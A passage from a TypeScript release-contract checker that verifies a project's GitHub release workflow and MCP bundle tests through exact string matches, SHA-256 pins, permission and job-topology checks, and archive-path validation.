    !inputs.consumer.includes("templates.resourceTemplates.map((template) => template.uriTemplate)") ||
    !inputs.consumer.includes('["obsidian://note/{+notePath}"]') ||
    !inputs.consumer.includes("optional dependency leaked") ||
    !inputs.consumer.includes('entries.get("sbom.cdx.json")') ||
    !inputs.consumer.includes('entries.get("third-party-licenses.json")') ||
    !inputs.consumer.includes("license inventory misses installed packages") ||
    !inputs.consumer.includes("content inventory sidecar differs from bundled inventory") ||
    !inputs.consumer.includes("SBOM sidecar differs from bundled SBOM") ||
    !inputs.consumer.includes("SCRATCH_MARKER") ||
    !inputs.consumer.includes("scratch identity changed") ||
    !inputs.consumer.includes("ownership token changed") ||
    !inputs.consumer.includes('from "./lib/mcpb-safety.mjs"') ||
    !inputs.consumer.includes("portableArchiveKey") ||
    !inputs.consumer.includes("MCPB-outside-vault-canary-must-never-leak") ||
    !inputs.consumer.includes("traversal must be explicitly refused") ||
    !inputs.consumer.includes("positive consumer calls must cover every Basic tool exactly once") ||
    !inputs.consumer.includes("Basic session changed vault paths, physical identities, bytes, modes, or timestamps") ||
    !inputs.consumer.includes('manifest.user_config.vault.type, "directory"') ||
    !inputs.consumer.includes("dev: stat.dev") ||
    !inputs.consumer.includes("ino: stat.ino") ||
    !inputs.consumer.includes("ctime_ms: stat.ctimeMs") ||
    !inputs.consumer.includes("canaryBefore") ||
    !inputs.consumer.includes("outside-vault canary identity changed") ||
    !inputs.consumer.includes("live tool is not annotated read-only") ||
    !inputs.consumer.includes("optional dependency identity leaked") ||
    !inputs.consumer.includes("nativeBinaryReason") ||
    !inputs.consumer.includes("native executable leaked into Basic MCPB") ||
    !inputs.consumer.includes('"@hono/node-server": "^2.1.8"') ||
    !inputs.consumer.includes('hono: "^4.13.18"') ||
    !inputs.consumer.includes('archivedPackageVersions.get("@hono/node-server")') ||
    !inputs.consumer.includes('["2.1.11"]') ||
    !inputs.consumer.includes('archivedPackageVersions.get("hono")') ||
    !inputs.consumer.includes('["4.13.23"]') ||
    !inputs.consumer.includes("stranded embedding index and activation guard") ||
    !inputs.consumer.includes("Basic session changed isolated cache sentinel paths") ||
    !inputs.consumer.includes("XDG_CACHE_HOME") ||
    !inputs.consumer.includes(MCPB_HYBRID_POSITIVE_ASSERTION) ||
    !inputs.consumer.includes(MCPB_HYBRID_ABSENT_QUERY) ||
    !inputs.consumer.includes(MCPB_HYBRID_NEGATIVE_ASSERTION) ||
    !inputs.consumer.includes(MCPB_HYBRID_FALSE_HIT_ASSERTION) ||
    !inputs.consumer.includes("server died after negative controls")
  ) {
    problems.push(
      "MCPB consumer must prove exact inventory, transparency records, resources, omitted deps, negatives, and post-refusal liveness"
    );
  }
  const assetPhaseIndex = inputs.release.indexOf("- name: Upload Basic MCPB asset, checksum, and provenance");
  const visibilityPollIndex = inputs.release.indexOf(MCPB_RELEASE_VISIBILITY_POLL);
  const visibilityRefreshIndex = inputs.release.indexOf(MCPB_RELEASE_VISIBILITY_REFRESH, visibilityPollIndex);
  const visibilityCountIndex = inputs.release.indexOf("RELEASE_COUNT=$(printf", visibilityRefreshIndex);
  const visibilityDuplicateIndex = inputs.release.indexOf(
    MCPB_RELEASE_VISIBILITY_DUPLICATE_GUARD,
    visibilityCountIndex
  );
  const visibilityBreakIndex = inputs.release.indexOf(
    'if [ "$RELEASE_COUNT" -eq 1 ]; then break; fi',
    visibilityDuplicateIndex
  );
  const visibilityTimeoutIndex = inputs.release.indexOf(MCPB_RELEASE_VISIBILITY_TIMEOUT_GUARD, visibilityBreakIndex);
  const visibilityWaitIndex = inputs.release.indexOf(MCPB_RELEASE_VISIBILITY_WAIT, visibilityTimeoutIndex);
  const visibilityDoneIndex = inputs.release.indexOf("          done", visibilityWaitIndex);
  const assetReleaseJsonIndex = inputs.release.indexOf("RELEASE_JSON=$(printf", visibilityDoneIndex);
  const visibilityPollIsSafe =
    assetPhaseIndex >= 0 &&
    visibilityPollIndex > assetPhaseIndex &&
    visibilityRefreshIndex > visibilityPollIndex &&
    visibilityCountIndex > visibilityRefreshIndex &&
    visibilityDuplicateIndex > visibilityCountIndex &&
    visibilityBreakIndex > visibilityDuplicateIndex &&
    visibilityTimeoutIndex > visibilityBreakIndex &&
    visibilityWaitIndex > visibilityTimeoutIndex &&
    visibilityDoneIndex > visibilityWaitIndex &&
    assetReleaseJsonIndex > visibilityDoneIndex;
  const remoteTagIdentityStepNames = [
    "Preflight existing GitHub release and every Basic asset before npm",
    "Publish with provenance or verify an exact prior publication",
    "Prepare draft GitHub Release",
    "Upload Basic MCPB asset, checksum, and provenance",
    MCP_REGISTRY_STEP_NAME
  ];
  const remoteTagIdentityExpectedCalls = [1, 2, 3, 7, 5];
  const remoteTagIdentityMarker = "assert_remote_tag_identity() {";
  const remoteTagIdentityRuns = remoteTagIdentityStepNames.map((name) =>
    name === "Upload Basic MCPB asset, checksum, and provenance"
      ? releaseTransactionFixture
      : runBody(namedStep(releaseSteps, name))
  );
  const remoteTagIdentityBodies = remoteTagIdentityRuns.map((body) => {
    if (mutationMatchCount(body, remoteTagIdentityMarker) !== 1) return "";
    const start = body.indexOf(remoteTagIdentityMarker);
    const end = body.indexOf("\n}", start + remoteTagIdentityMarker.length);
    const endLineBreak = end < 0 ? -1 : body.indexOf("\n", end + 2);
    const endLineEnd = endLineBreak < 0 ? body.length : endLineBreak;
    if (end < 0 || body.slice(end + 2, endLineEnd).length !== 0) return "";
    return start >= 0 && end > start ? body.slice(start, end + 2) : "";
  });
  const canonicalRemoteTagIdentityBody = remoteTagIdentityBodies[0] ?? "";
  const remoteTagIdentityIsCanonical =
    canonicalRemoteTagIdentityBody.length > 0 &&
    remoteTagIdentityBodies.every((body) => body === canonicalRemoteTagIdentityBody) &&
    remoteTagIdentityRuns.every((body, index) => {
      const expectedCalls = remoteTagIdentityExpectedCalls[index];
      return (
        expectedCalls !== undefined &&
        (body.match(/^[ \t]*assert_remote_tag_identity[ \t]*$/gmu) ?? []).length === expectedCalls &&
        mutationMatchCount(body, "assert_remote_tag_identity") === expectedCalls + 1
      );
    }) &&
    createHash("sha256").update(canonicalRemoteTagIdentityBody, "utf8").digest("hex") ===
      "1c4171ada2237d39b1bcbd02a23ce69a6db4ed3843421d865ebb8795b7bdba76";
  const uploadStep = namedStep(releaseSteps, "Upload Basic MCPB asset, checksum, and provenance");
  const uploadWrapper = runBody(uploadStep);
  const uploadEnv = yamlRecord(uploadStep?.env);
  const expectedReleaseTransactionFixture = normalizedReleaseTransactionFixture(inputs.releaseTransaction);
  const releaseTransactionHasCanonicalLf =
    inputs.releaseTransaction.endsWith("\n") && !inputs.releaseTransaction.endsWith("\n\n");
  const releaseTransactionSnapshot = releaseTransactionHasCanonicalLf ? inputs.releaseTransaction.slice(0, -1) : "";
  const releaseTransactionHash = createHash("sha256").update(releaseTransactionSnapshot, "utf8").digest("hex");
  const releaseTransactionIsPinned =
    releaseTransactionHasCanonicalLf &&
    inputs.releaseTransaction.startsWith(`set -euo pipefail\n${LOWERCASE_PROXY_UNSET}\n`) &&
    !inputs.releaseTransaction.includes("${{") &&
    !inputs.releaseTransaction.includes("GH_TOKEN=") &&
    !inputs.releaseTransaction.includes("GITHUB_ENV") &&
    releaseTransactionFixture === expectedReleaseTransactionFixture &&
    uploadWrapper === releaseTransactionWrapper(releaseTransactionHash) &&
    uploadEnv?.MCPB_RELEASE_REPOSITORY === `\${{ github.repository }}` &&
    uploadEnv?.MCPB_RELEASE_CHANNEL === `\${{ steps.dist_tag.outputs.tag }}` &&
    uploadEnv?.MCPB_RELEASE_WORKFLOW_SHA === `\${{ github.workflow_sha }}` &&
    uploadWrapper.length <= GITHUB_RUN_CHARACTER_LIMIT;
  if (
    !releaseTransactionIsPinned ||
    inputs.release.includes("npm run mcpb:build") ||
    !inputs.release.includes("Download exact CI-gated Basic MCPB release asset") ||
    !inputs.release.includes("actions: read") ||
    inputs.release.includes("checks: read") ||
    !inputs.release.includes('node-version: "22.13.0"') ||
    !inputs.release.includes(
      "actions/workflows/ci.yml/runs?branch=main&event=push&head_sha=$SOURCE_SHA&per_page=100"
    ) ||
    inputs.release.includes("--status success") ||
    !inputs.integrity.includes("export function evaluateMcpbReleaseState") ||
    !inputs.integrity.includes("export function evaluateConvergentCount") ||
    !inputs.integrity.includes("export function evaluateReleaseChecks") ||
    !inputs.integrity.includes("export function flattenPaginatedArrays") ||
    !inputs.integrity.includes("export function flattenPaginatedField") ||
    !inputs.integrity.includes('workflowRun.name !== "CI"') ||
    !inputs.integrity.includes('workflowRun.path !== ".github/workflows/ci.yml"') ||
    !inputs.integrity.includes("job.run_id !== trustedRun.id") ||
    !inputs.integrity.includes("job.run_attempt > trustedRun.run_attempt") ||
    !inputs.integrity.includes("duplicate required CI job in exact workflow-run attempt") ||
    !inputs.integrity.includes("Number.isSafeInteger(value)") ||
    !inputs.integrity.includes("GitHub release state must explicitly contain release and assets") ||
    !inputs.integrity.includes("release.name !== expected.name") ||
    !inputs.integrity.includes("release.body !== expected.body") ||
    !inputs.integrity.includes("name: process.env.EXPECTED_RELEASE_NAME") ||
    mutationMatchCount(inputs.integrity, "body: process.env.EXPECTED_RELEASE_BODY") !== 1 ||
    !inputs.integrity.includes("export function extractReleaseBody") ||
    !inputs.integrity.includes("export function createReleaseBodyFile") ||
    !inputs.integrity.includes("export function auditReleaseBodyFile") ||
    mutationMatchCount(inputs.integrity, 'mode === "release-body-create"') !== 1 ||
    mutationMatchCount(inputs.integrity, 'mode === "release-body-audit"') !== 1 ||
    !inputs.integrity.includes("if (process.argv.length !== 5)") ||
    !inputs.integrity.includes("if (process.argv.length !== 7)") ||
    mutationMatchCount(inputs.integrity, "sha256: process.env.EXPECTED_RELEASE_BODY_SHA256") !== 1 ||
    mutationMatchCount(inputs.integrity, "bytes: process.env.EXPECTED_RELEASE_BODY_BYTES") !== 1 ||
    mutationMatchCount(inputs.integrity, "chars: process.env.EXPECTED_RELEASE_BODY_CHARS") !== 1 ||
    !inputs.integrity.includes("const releaseBody = readAuditedReleaseBodyFile(") ||
    mutationMatchCount(inputs.integrity, "body: releaseBody") !== 1 ||
    inputs.integrity.includes("EXPECTED_RELEASE_BODY_FILE") ||
    !inputs.integrity.includes("isExactSha256DigestOrNull") ||
    !inputs.integrity.includes("paginated asset element has an invalid identity") ||
    !inputs.integrity.includes("export function candidateRunIds") ||
    !inputs.integrity.includes("export function evaluateMcpbCandidateRun") ||
    !inputs.integrity.includes("export function assertMcpbAssetVersion") ||
    !inputs.integrity.includes("export function assertChannelVersionAdvance") ||
    !inputs.integrity.includes('asset.state !== "uploaded"') ||
    !inputs.integrity.includes('asset.content_type !== "application/octet-stream"') ||
    !inputs.integrity.includes("asset.size <= 0") ||
    !inputs.integrity.includes("/^sha256:[0-9a-f]{64}$/u.test(asset.digest)") ||
    !inputs.integrity.includes('if (prerelease !== "true" && prerelease !== "false")') ||
    inputs.integrity.includes("release.target_commitish") ||
    !inputs.release.includes('node scripts/check-release-integrity.mjs asset-version "$VERSION"') ||
    !inputs.release.includes("node scripts/check-release-integrity.mjs candidate-runs") ||
    !inputs.release.includes('\n              candidate "$SOURCE_SHA"') ||
    !inputs.release.includes("{workflow_run: $workflow_run, jobs: $jobs, artifacts: $artifacts}") ||
    !/node scripts\/check-release-integrity\.mjs \\\s+candidate/u.test(inputs.release) ||
    (inputs.release.match(/node scripts\/check-release-integrity\.mjs release-state/g) ?? []).length !== 2 ||
    (inputs.release.match(/release-state "\$TAG" "\$EXPECTED_PRERELEASE"/g) ?? []).length !== 3 ||
    (inputs.release.match(/EXPECTED_RELEASE_NAME="\$TAG" EXPECTED_RELEASE_BODY="\$NOTES"/g) ?? []).length !== 3 ||
    mutationMatchCount(
      inputs.release,
      '# Frozen release.m389 identity anchor only: awk -v heading="## [$VERSION] — "'
    ) !== 3 ||
    (inputs.release.match(/^[ \t]*NOTES=\$\(awk/gmu) ?? []).length !== 0 ||
    inputs.release.includes('release-state "$TAG" "$SOURCE_SHA"') ||
    !inputs.release.includes("build_artifact_id:") ||
    !inputs.release.includes("build_artifact_digest:") ||
    !inputs.release.includes("build_run_attempt:") ||
    !inputs.release.includes('echo "build_run_attempt=$PINNED_RUN_ATTEMPT" >> "$GITHUB_OUTPUT"') ||
    !inputs.release.includes('echo "artifact_id=$PINNED_ARTIFACT_ID" >> "$GITHUB_OUTPUT"') ||
    !inputs.release.includes('echo "artifact_digest=$PINNED_ARTIFACT_DIGEST" >> "$GITHUB_OUTPUT"') ||
    !inputs.release.includes("actions/runs/$CANDIDATE_RUN_ID/jobs?filter=all&per_page=100") ||
    !inputs.release.includes("actions/runs/$CANDIDATE_RUN_ID/artifacts?per_page=100") ||
    !inputs.release.includes("CI_RUN_PAGES=$(gh_read api --paginate --slurp") ||
    !inputs.release.includes("\n          RUN_PAGES=$(gh_read api --paginate --slurp") ||
    !inputs.release.includes("JOB_PAGES=$(gh_read api --paginate --slurp") ||
    !inputs.release.includes("ARTIFACT_PAGES=$(gh_read api --paginate --slurp") ||
    !inputs.release.includes(MCPB_ACTIONS_ARTIFACT_DOWNLOAD) ||
    !inputs.release.includes('ACTUAL_ARTIFACT_DIGEST="sha256:$(sha256sum "$CANDIDATE_ZIP"') ||
    !inputs.release.includes("Downloaded Actions artifact digest differs from the selected API identity") ||
    !visibilityPollIsSafe ||
    !inputs.release.includes(MCPB_RELEASE_VISIBILITY_POLL_WITH_REFRESH) ||
    !inputs.release.includes('import { portableArchivePath } from "./scripts/lib/mcpb-safety.mjs"') ||
    !inputs.release.includes('echo "build_run_id=$CI_RUN_ID" >> "$GITHUB_OUTPUT"') ||
    !inputs.release.includes('CI_RUN_ID=""') ||
    !inputs.release.includes('PROVENANCE_RUN_ID=""') ||
    !inputs.release.includes(`"\${PINNED_RUN_ATTEMPT:--}"`) ||
    !inputs.release.includes('"$CANDIDATE_RUN_ID" != "$PROVENANCE_RUN_ID"') ||
    !inputs.release.includes("npm run mcpb:verify") ||
    !inputs.release.includes("Existing release provenance does not identify this source/artifact") ||
    !inputs.integrity.includes(`mcpb-basic-candidate-\${producerAttempt}`) ||
    !inputs.release.includes("Existing release $TAG has incompatible tag, channel, or draft identity") ||
    (inputs.release.match(/releases\?per_page=100/g) ?? []).length < 4 ||
    !inputs.release.includes("assets?per_page=100") ||
    inputs.release.includes("/releases/tags/") ||
    inputs.release.includes("gh release download") ||
    mutationMatchCount(inputs.release, MCPB_PREFLIGHT_ASSET_COMPARE) !== 1 ||
    inputs.release.includes("git ls-remote --tags origin") ||
    !remoteTagIdentityIsCanonical ||
    (inputs.release.match(/assert_remote_tag_identity\(\) \{/g) ?? []).length !== 3 ||
    (inputs.release.match(/git\/ref\/tags\/\$TAG/g) ?? []).length !== 6 ||
    (inputs.release.match(/git\/tags\/\$TAG_OBJECT_SHA/g) ?? []).length !== 3 ||
    (inputs.release.match(/TAG_REF_CONFIRM_JSON/g) ?? []).length !== 6 ||
    (inputs.release.match(/\.sha == \$tag_object_sha and \.tag == \$tag/g) ?? []).length !== 3 ||
    (inputs.release.match(/\.type == "commit" and \.sha == \$sha/g) ?? []).length !== 3 ||
    (inputs.release.match(/\.type == "tag" and \.sha == \$sha/g) ?? []).length !== 3 ||
    inputs.release.includes("target_commitish") ||
    inputs.release.includes("--target") ||
    !inputs.release.includes("--verify-tag") ||
    !inputs.release.includes("--draft") ||
    !inputs.release.includes("Published release $TAG is partial") ||
    !inputs.release.includes("Final release contains unexpected asset") ||
    !inputs.release.includes("Final release does not contain exactly one $NAME") ||
    !inputs.release.includes("group: release-publication") ||
    !inputs.release.includes("cancel-in-progress: false") ||
    !inputs.release.includes("CONFIRM_UPLOAD_URL=$(printf '%s' \"$CONFIRM_RELEASE\" | jq -er") ||
    !inputs.release.includes('[ "$CONFIRM_UPLOAD_URL" != "$EXPECTED_UPLOAD_URL" ]') ||
    !inputs.release.includes(`UPLOAD_BASE=\${CONFIRM_UPLOAD_URL%%\\{*}`) ||
    !inputs.release.includes(
      `https://uploads.github.com/repos/\${{ github.repository }}/releases/$RELEASE_ID/assets{?name,label}`
    ) ||
    !inputs.release.includes("ENCODED_NAME=$(printf '%s' \"$NAME\" | jq -sRr @uri)") ||
    !inputs.release.includes('--data-binary "@$LOCAL_ASSET"') ||
    inputs.release.includes("--hostname uploads.github.com") ||
    (inputs.release.match(/node scripts\/check-release-integrity\.mjs channel-advance/g) ?? []).length !== 1 ||
    !inputs.release.includes("assert_stable_github_advance") ||
    (inputs.release.includes("gh release upload") && inputs.release.includes("--clobber")) ||
    githubReleaseTransactionProblems(inputs.release).length !== 0 ||
    !inputs.release.includes("SOURCE_SHA=$(git rev-parse HEAD)") ||
    !inputs.release.includes("source_sha: process.env.SOURCE_SHA") ||
    !inputs.release.includes("build_workflow_run:") ||
    !inputs.release.includes("process.env.BUILD_CI_RUN_ID") ||
    inputs.release.includes("release_workflow_run:") ||
    !inputs.release.includes(`release: \`\${process.env.GITHUB_SERVER_URL}`) ||
    !inputs.release.includes("checksum:") ||
    !inputs.release.includes("content_manifest:") ||
    !inputs.release.includes("sbom:") ||
    !inputs.release.includes("third_party_licenses:") ||
    !inputs.release.includes("content_manifest_sha256: process.env.CONTENT_SHA256") ||
    !inputs.release.includes("sbom_sha256: process.env.SBOM_SHA256") ||
    !inputs.release.includes("third_party_licenses_sha256: process.env.LICENSES_SHA256") ||
    !inputs.release.includes('packer: "@anthropic-ai/mcpb@2.1.2"')
  ) {
    problems.push(
      "release must reuse exact CI-gated MCPB bytes, re-verify them, and attach transparency records with checkout provenance"
    );
  }
  return problems;
}

const MCPB_SPLIT_RELEASE_CONTRACT_PROBLEM =
  "split release jobs must preserve exact handoff, authority, publication, and stable-only registry semantics";
const MCPB_RELEASE_STATE_CONTRACT_PROBLEM =
  "release state machine must preflight all deterministic assets before npm, then draft/upload/publish";
const MCPB_CI_ARTIFACT_CONTRACT_PROBLEM =
  "release must reuse exact CI-gated MCPB bytes, re-verify them, and attach transparency records with checkout provenance";

function mcpbSplitReleaseProblems(inputs: {
  entrypoint: string;
  integrity: string;
  npmArtifact: string;
  release: string;
  releaseTransaction: string;
}): string[] {
  const fail = (_stage: string) => [
    MCPB_SPLIT_RELEASE_CONTRACT_PROBLEM,
    MCPB_RELEASE_STATE_CONTRACT_PROBLEM,
    MCPB_CI_ARTIFACT_CONTRACT_PROBLEM
  ];
  const normalizedTransactionFixture = normalizedReleaseTransactionFixture(inputs.releaseTransaction);
  const serializedTransactionFixture = normalizedTransactionFixture
    .split("\n")
    .map((line) => `          ${line}`)
    .join("\n");
  const transactionFixtureSuffix =
    normalizedTransactionFixture.length > 0
      ? `\n${RELEASE_TRANSACTION_FIXTURE_KEY}: |\n${serializedTransactionFixture}\n`
      : "";
  const releaseWorkflow =
    transactionFixtureSuffix.length > 0 && inputs.release.endsWith(transactionFixtureSuffix)
      ? `${inputs.release.slice(0, -transactionFixtureSuffix.length)}\n`
      : inputs.release;
  let document: YamlRecord | null;
  let jobs: YamlRecord | null;
  try {
    document = yamlRecord(load(releaseWorkflow));
    jobs = yamlRecord(document?.jobs);
  } catch {
    return fail("parse");
  }
  if (document === null || jobs === null) return fail("document");

  const splitJobIds = ["verify", "github_release"] as const;
  const exactArray = (value: unknown, expected: readonly string[]) =>
    Array.isArray(value) && JSON.stringify(value) === JSON.stringify(expected);
  const exactKeys = (value: YamlRecord | null, expected: readonly string[]) =>
    value !== null && JSON.stringify(Object.keys(value).sort()) === JSON.stringify([...expected].sort());
  const exactRecord = (value: unknown, expected: Readonly<Record<string, unknown>>) => {
    const record = yamlRecord(value);
    return (
      record !== null &&
      JSON.stringify(Object.keys(record).sort()) === JSON.stringify(Object.keys(expected).sort()) &&
      Object.entries(expected).every(([key, expectedValue]) => record[key] === expectedValue)
    );
  };
  const digest = (source: string) => createHash("sha256").update(source, "utf8").digest("hex");
  if (
    digest(readFileSync(new URL("./release-split-contract-fixtures.ts", import.meta.url), "utf8")) !==
      SPLIT_FIXTURE_SHA256 ||
    digest(
      JSON.stringify({
        SPLIT_CONTRACT_SHA256,
        SPLIT_FORBIDDEN_PUBLICATION_MARKERS,
        SPLIT_FULL_ARCHIVE_MANIFEST_BINDING,
        SPLIT_GITHUB_RELEASE_NEEDS,
        SPLIT_HANDOFF_FILES,
        SPLIT_RELEASE_ASSET_ASSIGNMENT_BODY,
        SPLIT_RELEASE_ASSET_INVENTORY,
        SPLIT_RELEASE_DIRECTIVE_PATH,
        SPLIT_REVIEWED_IDENTITY_BODIES,
        SPLIT_STEP_OWNERS,
        SPLIT_VERIFY_OUTPUTS,
        SPLIT_VERIFY_STEP_NAMES
      })
    ) !== SPLIT_PROJECTION_SHA256 ||
    digest(inputs.integrity) !== SPLIT_CONTRACT_SHA256.integritySource ||
    digest(inputs.npmArtifact) !== SPLIT_CONTRACT_SHA256.npmArtifactSource ||
    digest(inputs.entrypoint) !== SPLIT_CONTRACT_SHA256.entrypointSource ||
    digest(inputs.releaseTransaction) !== SPLIT_CONTRACT_SHA256.githubTransactionSource
  ) {
    return fail("privileged-sources");
  }
  const verify = yamlRecord(jobs.verify);
  const githubRelease = yamlRecord(jobs.github_release);
  if (
    verify === null ||
    githubRelease === null ||
    "publish" in jobs ||
    "npm_publish" in jobs ||
    "mcp_registry" in jobs ||
    !exactKeys(document, ["concurrency", "jobs", "name", "on", "permissions"]) ||
    document.name !== "Release to GitHub" ||
    !exactRecord(document.concurrency, { group: "release-publication", "cancel-in-progress": false }) ||
    JSON.stringify(Object.keys(jobs)) !== JSON.stringify(splitJobIds) ||
    !exactRecord(document.permissions, {}) ||
    !exactKeys(verify, ["env", "name", "outputs", "permissions", "runs-on", "steps", "timeout-minutes"]) ||
    verify.name !== "Verify exact tagged SHA and assemble canonical handoff" ||
    verify["runs-on"] !== "ubuntu-latest" ||
    !exactRecord(verify.env, { BASH_ENV: "" }) ||
    !exactRecord(verify.outputs, SPLIT_VERIFY_OUTPUTS) ||
    Number(verify["timeout-minutes"]) !== 240 ||
    !exactRecord(verify.permissions, { actions: "read", contents: "read" }) ||
    !exactKeys(githubRelease, [
      "environment",
      "if",
      "name",
      "needs",
      "permissions",
      "runs-on",
      "steps",
      "timeout-minutes"
    ]) ||
    githubRelease.name !== "Publish exact GitHub Release assets" ||
    githubRelease["runs-on"] !== "ubuntu-latest" ||
    !exactArray(githubRelease.needs, SPLIT_GITHUB_RELEASE_NEEDS) ||
    Number(githubRelease["timeout-minutes"]) !== 120 ||
    !exactRecord(githubRelease.permissions, { actions: "read", contents: "write" }) ||
    !exactRecord(githubRelease.environment, { name: "github-release" }) ||
    githubRelease.if !== `\${{ !cancelled() && needs.verify.result == 'success' }}`
  ) {
    return fail("topology");
  }

  const jobSteps = new Map<string, YamlRecord[]>([
    ["verify", yamlSteps(verify)],
    ["github_release", yamlSteps(githubRelease)]
  ]);
  const ownerOf = (name: string) =>
    Array.from(jobSteps, ([jobId, steps]) => ({
      jobId,
      count: steps.filter((step) => step.name === name).length
    })).filter(({ count }) => count > 0);
  const privilegedSteps = Array.from(jobSteps)
    .filter(([jobId]) => jobId !== "verify")
    .flatMap(([, steps]) => steps);
  const allReleaseSteps = Array.from(jobSteps).flatMap(([, steps]) => steps);
  const verifySteps = jobSteps.get("verify") ?? [];
  const githubSteps = jobSteps.get("github_release") ?? [];
  if (
    digest(JSON.stringify(verifySteps)) !== SPLIT_CONTRACT_SHA256.verifySteps ||
    verifySteps.length !== 21 ||
    githubSteps.length !== 4 ||
    SPLIT_STEP_OWNERS.some(([name, expectedJob]) => {
      const owners = ownerOf(name);
      return owners.length !== 1 || owners[0]?.jobId !== expectedJob || owners[0].count !== 1;
    }) ||
    allReleaseSteps.some((step) => "continue-on-error" in step || "if" in step) ||
    privilegedSteps.some((step) => {
      const uses = String(step.uses ?? "");
      const body = runBody(step);
      return (
        uses.startsWith("actions/checkout@") ||
        uses.startsWith("./") ||
        body.includes("$GITHUB_WORKSPACE") ||
        /^\s*(?:npm|npx|pnpm|yarn)\s+(?:ci|exec|install|pack|run|test)\b/mu.test(body)
      );
    })
  ) {
    return fail("owners");
  }

  const verifyStepNames = verifySteps.map((step) => step.name ?? step.uses);
  const githubStepNames = githubSteps.map((step) => step.name ?? step.uses);
  const unnamedVerifyRuns = verifySteps
    .filter((step) => step.name === undefined && step.uses === undefined)
    .map((step) => step.run);
  if (
    JSON.stringify(verifyStepNames) !== JSON.stringify(SPLIT_VERIFY_STEP_NAMES) ||
    JSON.stringify(unnamedVerifyRuns) !== JSON.stringify(["npm run lint", "npm run build"]) ||
    JSON.stringify(githubStepNames) !==
      JSON.stringify([
        "Download and verify exact release handoff",
        "Assert reviewed privileged code identity",
        "Prepare draft GitHub Release",
        "Upload and publish the exact reviewed GitHub Release transaction"
      ])
  ) {
    return fail("step-inventory");
  }

  const handoffStep = namedStep(verifySteps, "Assemble exact verified release handoff");
  const handoffUpload = namedStep(verifySteps, "Upload exact verified release handoff");
  const handoffRun = runBody(handoffStep);
  const handoffUploadWith = yamlRecord(handoffUpload?.with);
  const downstreamDownloadSteps = [namedStep(githubSteps, "Download and verify exact release handoff")];
  const downstreamDownloadRuns = downstreamDownloadSteps.map(runBody);
  const canonicalDownloadRun = downstreamDownloadRuns[0] ?? "";
  const reviewedIdentitySteps = [namedStep(githubSteps, "Assert reviewed privileged code identity")];
  const recordDigest = (value: unknown) => {
    const record = yamlRecord(value);
    if (record === null) return "";
    const sorted = Object.fromEntries(Object.entries(record).sort(([left], [right]) => left.localeCompare(right)));
    return digest(JSON.stringify(sorted));
  };
  if (
    handoffStep?.id !== "handoff" ||
    digest(handoffRun) !== SPLIT_CONTRACT_SHA256.handoffAssembly ||
    !handoffRun.includes('cp -- "$RELEASE_BODY" "$HANDOFF_ROOT/release-notes.md"') ||
    handoffRun.includes('mv -- "$HANDOFF_ROOT/$(basename "$RELEASE_BODY")"') ||
    !handoffRun.includes("find . -type f ! -name release-files.sha256 -print0 | LC_ALL=C sort -z |") ||
    !handoffRun.includes("xargs -0 sha256sum > release-files.sha256") ||
    !handoffRun.includes("sha256sum -c release-files.sha256") ||
    handoffUpload?.id !== "handoff_upload" ||
    handoffUpload?.uses !== "actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a" ||
    handoffUploadWith?.name !== `release-handoff-\${{ github.sha }}-\${{ github.run_attempt }}` ||
    handoffUploadWith?.path !== `\${{ runner.temp }}/release-handoff` ||
    handoffUploadWith?.["if-no-files-found"] !== "error" ||
    handoffUploadWith?.["include-hidden-files"] !== true ||
    handoffUploadWith?.["retention-days"] !== 2 ||
    handoffUploadWith?.["compression-level"] !== 0 ||
    canonicalDownloadRun.length === 0 ||
    digest(canonicalDownloadRun) !== SPLIT_CONTRACT_SHA256.handoffDownload ||
    downstreamDownloadRuns.some((body) => body !== canonicalDownloadRun) ||
    !canonicalDownloadRun.includes('ACTUAL_HANDOFF_DIGEST="$(sha256sum "$HANDOFF_ZIP" | awk') ||
    !canonicalDownloadRun.includes(
      '"repos/$GITHUB_REPOSITORY/actions/artifacts/$HANDOFF_ARTIFACT_ID/zip" > "$HANDOFF_ZIP"'
    ) ||
    !canonicalDownloadRun.includes('[ "$ACTUAL_HANDOFF_DIGEST" != "$EXPECTED_HANDOFF_DIGEST" ]') ||
    !canonicalDownloadRun.includes("len(names) != len(set(names)) or set(names) != expected") ||
    !canonicalDownloadRun.includes('path.is_absolute() or ".." in path.parts or "\\\\" in info.filename') ||
    !canonicalDownloadRun.includes("stat.S_IFMT(mode) not in (0, stat.S_IFREG)") ||
    !canonicalDownloadRun.includes("sha256sum -c release-files.sha256") ||
    SPLIT_HANDOFF_FILES.some((entry) => !canonicalDownloadRun.includes(entry)) ||
    downstreamDownloadSteps.some((step) => {
      const env = yamlRecord(step?.env);
      return (
        !exactKeys(step ?? null, ["env", "name", "run", "shell"]) ||
        step?.shell !== "/bin/bash --noprofile --norc -p -e -o pipefail {0}" ||
        !exactRecord(env, {
          BASH_ENV: "",
          ENV: "",
          SHELLOPTS: "",
          PS4: "",
          GH_HOST: "github.com",
          GH_ENTERPRISE_TOKEN: "",
          GITHUB_ENTERPRISE_TOKEN: "",
          GH_TOKEN: `\${{ github.token }}`,
          HANDOFF_ARTIFACT_ID: `\${{ needs.verify.outputs.handoff_artifact_id }}`,
          EXPECTED_HANDOFF_DIGEST: `\${{ needs.verify.outputs.handoff_digest }}`,
          EXPECTED_VERSION: `\${{ needs.verify.outputs.version }}`,
          EXPECTED_TAG: `\${{ needs.verify.outputs.tag }}`,
          EXPECTED_SOURCE_SHA: `\${{ needs.verify.outputs.source_sha }}`,
          EXPECTED_CHANNEL: `\${{ needs.verify.outputs.channel }}`
        })
      );
    }) ||
    reviewedIdentitySteps.some((step, index) => {
      const body = runBody(step);
      return (
        JSON.stringify(Object.keys(step ?? {}).sort()) !==
          JSON.stringify(["name", "run", "shell", "working-directory"]) ||
        step?.shell !== "/bin/bash --noprofile --norc -p -e -o pipefail {0}" ||
        step?.["working-directory"] !== `\${{ runner.temp }}/release-handoff` ||
        body !== SPLIT_REVIEWED_IDENTITY_BODIES[index]
      );
    })
  ) {
    return fail("handoff");
  }

  const preflightStep = namedStep(verifySteps, "Preflight existing GitHub release and every release asset");
  const fullArchiveStep = namedStep(verifySteps, "Prepare deterministic Full release archive");
  const githubPrepareStep = namedStep(githubSteps, "Prepare draft GitHub Release");
  const githubTransactionStep = namedStep(
    githubSteps,
    "Upload and publish the exact reviewed GitHub Release transaction"
  );
  const preflightRun = runBody(preflightStep);
  const fullArchiveRun = runBody(fullArchiveStep);
  const releaseTransactionHasCanonicalLf =
    inputs.releaseTransaction.endsWith("\n") && !inputs.releaseTransaction.endsWith("\n\n");
  const tagProofCounts = [
    "git/ref/tags/$TAG",
